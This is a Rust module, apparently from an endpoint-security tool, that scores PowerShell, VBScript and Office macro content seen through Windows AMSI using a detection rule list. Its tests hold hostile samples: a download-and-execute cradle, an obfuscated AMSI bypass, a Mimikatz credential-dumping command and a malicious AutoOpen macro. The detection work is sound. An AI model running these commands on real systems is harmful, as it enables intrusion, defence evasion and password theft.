//! Analyse des **scripts exécutés** (PowerShell, VBScript, JScript, macros
//! Office, assemblages .NET chargés en mémoire), tels que Windows les
//! transmet à l'interface AMSI juste avant de les exécuter : le contenu est
//! alors **désobfusqué** (un script encodé en Base64 apparaît en clair).
//!
//! Ce module ne dépend pas de Windows : il reçoit le contenu et le nom de
//! l'application, et rend un score avec des raisons lisibles. Le service
//! l'alimente depuis le fournisseur ETW de l'AMSI (voir `nguba-service`).

use crate::hidden::hidden;
use serde::Serialize;

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
pub struct Reason {
    pub points: u32,
    pub text: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct ScriptAnalysis {
    /// 0 à 100.
    pub score: u32,
    pub reasons: Vec<Reason>,
    /// Début du script (300 caractères), pour le journal.
    pub excerpt: String,
    pub chars: usize,
}

/// Seuil d'alerte.
pub const ALERT: u32 = 50;
/// Seuil d'arrêt du processus (si le blocage est activé).
pub const BLOCK: u32 = 80;

/// Décode le contenu AMSI : UTF-16 petit-boutiste le plus souvent (PowerShell,
/// VBScript, JScript), sinon UTF-8 / octets bruts (macros, assemblages).
pub fn decode(content: &[u8]) -> String {
    let looks_utf16 = content.len() >= 4 && content.len().is_multiple_of(2) && {
        let odd_zero = content.iter().skip(1).step_by(2).take(400).filter(|b| **b == 0).count();
        let n = (content.len() / 2).min(400);
        odd_zero * 10 >= n * 6
    };
    if looks_utf16 {
        let u: Vec<u16> = content.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes(*c)).collect();
        String::from_utf16_lossy(&u)
    } else {
        String::from_utf8_lossy(content).into_owned()
    }
}

/// Retire les astuces d'écriture qui servent à cacher des mots-clés
/// (`I`+`E`+`X`, accents graves PowerShell, casse mélangée, espaces) pour
/// pouvoir chercher les mots-clés.
pub fn normalize(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        match c {
            '`' | '^' | '\'' | '"' | '+' | ' ' | '\t' | '\r' | '\n' => {}
            _ => out.extend(c.to_lowercase()),
        }
    }
    out
}

struct Rule {
    points: u32,
    /// Tous ces fragments (dans le texte normalisé) doivent être présents.
    all: &'static [&'static str],
    text: &'static str,
}

const RULES: &[Rule] = &[
    // Contournement de l'AMSI ou de la journalisation : presque toujours malveillant.
    Rule { points: 70, all: &["amsiutils"], text: "tente de désactiver l'analyse des scripts de Windows (AmsiUtils)" },
    Rule { points: 70, all: &["amsiinitfailed"], text: "tente de désactiver l'analyse des scripts de Windows (amsiInitFailed)" },
    Rule { points: 60, all: &["amsiscanbuffer", "virtualprotect"], text: "modifie en mémoire la fonction d'analyse des scripts (AmsiScanBuffer)" },
    Rule { points: 45, all: &["etweventwrite", "virtualprotect"], text: "désactive la journalisation des événements (EtwEventWrite)" },
    Rule { points: 40, all: &["scriptblocklogging", "enablescriptblocklogging"], text: "désactive la journalisation des scripts PowerShell" },
    Rule { points: 35, all: &["set-mppreference", "disablerealtimemonitoring"], text: "désactive la protection en temps réel de Microsoft Defender" },
    Rule { points: 30, all: &["add-mppreference", "exclusionpath"], text: "ajoute une exclusion à Microsoft Defender" },
    // Téléchargement et exécution en mémoire.
    Rule { points: 55, all: &["downloadstring", "iex"], text: "télécharge un script et l'exécute aussitôt en mémoire (DownloadString + IEX)" },
    Rule { points: 55, all: &["downloadstring", "invoke-expression"], text: "télécharge un script et l'exécute aussitôt en mémoire (DownloadString + Invoke-Expression)" },
    Rule { points: 50, all: &["invoke-webrequest", "iex"], text: "télécharge un contenu et l'exécute aussitôt (Invoke-WebRequest + IEX)" },
    Rule { points: 30, all: &["downloaddata", "reflection.assembly"], text: "télécharge un programme .NET et le charge en mémoire sans fichier" },
    Rule { points: 30, all: &["frombase64string", "reflection.assembly", "load("], text: "charge en mémoire un programme .NET caché en Base64" },
    Rule { points: 25, all: &["frombase64string", "iex"], text: "décode un contenu Base64 et l'exécute" },
    Rule { points: 25, all: &["frombase64string", "invoke-expression"], text: "décode un contenu Base64 et l'exécute" },
    Rule { points: 20, all: &["io.compression.gzipstream", "frombase64string"], text: "décompresse un contenu caché (Base64 + GZip), technique d'empaquetage de scripts malveillants" },
    // Injection de code et vol d'identifiants.
    Rule { points: 45, all: &["virtualalloc", "createthread", "marshal"], text: "écrit du code machine en mémoire et le lance (injection de « shellcode »)" },
    Rule { points: 40, all: &["writeprocessmemory", "createremotethread"], text: "injecte du code dans un autre programme" },
    Rule { points: 35, all: &["lsass", "minidump"], text: "copie la mémoire du processus des mots de passe de Windows (LSASS)" },
    Rule { points: 45, all: &["invoke-shellcode"], text: "outil d'attaque connu (Invoke-Shellcode, PowerSploit)" },
    Rule { points: 40, all: &["invoke-reflectivepeinjection"], text: "outil d'attaque connu (injection réflexive, PowerSploit)" },
    Rule { points: 35, all: &["net.sockets.tcpclient", "getstream", "iex"], text: "ouvre une console à distance (« reverse shell » PowerShell)" },
    Rule { points: 30, all: &["net.sockets.tcpclient", "getstream", "invoke-expression"], text: "ouvre une console à distance (« reverse shell » PowerShell)" },
    // Rançongiciel et effacement des traces.
    Rule { points: 45, all: &["vssadmindeleteshadows"], text: "supprime les copies de sauvegarde de Windows (préparation d'un rançongiciel)" },
    Rule { points: 40, all: &["win32_shadowcopy", "delete"], text: "supprime les copies de sauvegarde de Windows (WMI)" },
    Rule { points: 30, all: &["wevtutilcl"], text: "efface les journaux d'événements de Windows" },
    // Macros Office.
    Rule { points: 25, all: &["autoopen", "shell"], text: "macro qui lance un programme dès l'ouverture du document" },
    Rule { points: 25, all: &["document_open", "shell"], text: "macro qui lance un programme dès l'ouverture du document" },
    Rule { points: 25, all: &["wscript.shell", "run"], text: "script qui lance une commande (WScript.Shell)" },
    Rule { points: 20, all: &["msxml2.xmlhttp", "adodb.stream"], text: "script qui télécharge et enregistre un fichier (XMLHTTP + ADODB.Stream)" },
];

/// Analyse un script décodé exécuté par `app` (powershell, cscript, office...).
pub fn analyze(app: &str, text: &str) -> ScriptAnalysis {
    let norm = normalize(text);
    let mut reasons: Vec<Reason> = Vec::new();
    let mut seen = std::collections::HashSet::new();
    for r in RULES {
        if r.all.iter().all(|k| norm.contains(&normalize(k))) && seen.insert(r.text) {
            reasons.push(Reason { points: r.points, text: r.text.into() });
        }
    }
    // Obfuscation : beaucoup de concaténations ou de caractères construits.
    let concat = text.matches("'+'").count() + text.matches("\"+\"").count();
    let charcodes = text.to_ascii_lowercase().matches("[char]").count();
    let backticks = text.matches('`').count();
    if concat >= 15 || charcodes >= 15 || (backticks >= 20 && backticks * 40 > text.len()) {
        reasons.push(Reason { points: 20, text: "texte volontairement brouillé (mots coupés, caractères construits un par un)".into() });
    }
    // Noms gardés brouillés : voir `hidden.rs`.
    for (word, points, text) in [
        (hidden!("invoke-mimikatz"), 60, "outil de vol de mots de passe connu (Mimikatz)"),
        (hidden!("sekurlsa::"), 50, "commande de vol de mots de passe (Mimikatz)"),
    ] {
        if norm.contains(&word) {
            reasons.push(Reason { points, text: text.into() });
        }
    }
    // Très longue chaîne Base64 dans un script (charge cachée).
    if longest_base64_run(text) >= 2000 {
        reasons.push(Reason { points: 15, text: "contient une très longue donnée codée en Base64 (programme ou script caché)".into() });
    }
    // Contexte : script lancé par une application de bureautique.
    let a = app.to_ascii_lowercase();
    if ["winword", "excel", "powerpnt", "outlook", "msaccess", "vbe"].iter().any(|x| a.contains(x)) && !reasons.is_empty() {
        reasons.push(Reason { points: 10, text: "exécuté depuis une application de bureautique (document piégé possible)".into() });
    }
    reasons.sort_by_key(|x| std::cmp::Reverse(x.points));
    let score = reasons.iter().map(|r| r.points).sum::<u32>().min(100);
    let excerpt: String = text.chars().filter(|c| !c.is_control() || *c == ' ').take(300).collect();
    ScriptAnalysis { score, reasons, excerpt, chars: text.chars().count() }
}

fn longest_base64_run(s: &str) -> usize {
    let (mut best, mut cur) = (0, 0);
    for b in s.bytes() {
        if b.is_ascii_alphanumeric() || b == b'+' || b == b'/' || b == b'=' {
            cur += 1;
            best = best.max(cur);
        } else {
            cur = 0;
        }
    }
    best
}

#[cfg(test)]
mod tests {
    use super::*;

    fn utf16(s: &str) -> Vec<u8> {
        s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect()
    }

    #[test]
    fn decodes_utf16_and_utf8() {
        assert_eq!(decode(&utf16("Write-Host 'bonjour'")), "Write-Host 'bonjour'");
        assert_eq!(decode(b"MsgBox \"hello\""), "MsgBox \"hello\"");
    }

    #[test]
    fn download_cradle_and_amsi_bypass_score_high() {
        let s = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')";
        let a = analyze("powershell.exe", s);
        assert!(a.score >= ALERT, "{a:?}");
        // Obfusqué : mots coupés et accents graves.
        let s = "[Ref].Assembly.GetType('System.Management.Automation.'+'Amsi'+'Utils').GetField('amsi'+'Init'+'Failed','NonPublic,Static').SetValue($null,$true)";
        let a = analyze("powershell.exe", s);
        assert!(a.score >= BLOCK, "{a:?}");
        let s = "I`E`X (n`ew-ob`ject Net.WebClient).Down`loadString('http://x/y')";
        assert!(analyze("powershell.exe", s).score >= ALERT);
    }

    #[test]
    fn ordinary_admin_scripts_stay_low() {
        for s in [
            "Get-ChildItem C:\\Users -Recurse | Where-Object { $_.Length -gt 1GB } | Select-Object FullName, Length",
            "$s = Get-Service -Name wuauserv; if ($s.Status -ne 'Running') { Start-Service wuauserv }",
            "Import-Module ActiveDirectory; Get-ADUser -Filter * -Properties LastLogonDate | Export-Csv users.csv",
            "Invoke-WebRequest -Uri https://example.org/fichier.zip -OutFile $env:TEMP\\fichier.zip; Expand-Archive $env:TEMP\\fichier.zip",
            "Set WshShell = CreateObject(\"WScript.Shell\")\nMsgBox \"Bonjour\"",
        ] {
            let a = analyze("powershell.exe", s);
            assert!(a.score < ALERT, "{s} -> {a:?}");
        }
    }

    #[test]
    fn credential_theft_script() {
        let a = analyze("powershell.exe", "Invoke-Mimi`katz -Command 'sekurlsa::logonpasswords'");
        assert!(a.score >= BLOCK, "{a:?}");
    }

    #[test]
    fn office_macro_context() {
        let s = "Sub AutoOpen()\n Shell \"powershell -w hidden -c iex(iwr http://x)\"\nEnd Sub";
        let a = analyze("WINWORD.EXE", s);
        assert!(a.reasons.iter().any(|r| r.text.contains("bureautique")), "{a:?}");
        assert!(a.score >= 35);
    }

    #[test]
    fn hostile_input_is_safe() {
        let big = "A".repeat(3_000_000);
        let a = analyze("powershell.exe", &big);
        assert!(a.excerpt.len() <= 300 * 4);
        assert!(a.reasons.iter().any(|r| r.text.contains("Base64")));
        let _ = decode(&[0xff, 0xfe, 0x00]);
        let _ = decode(&[]);
    }
}
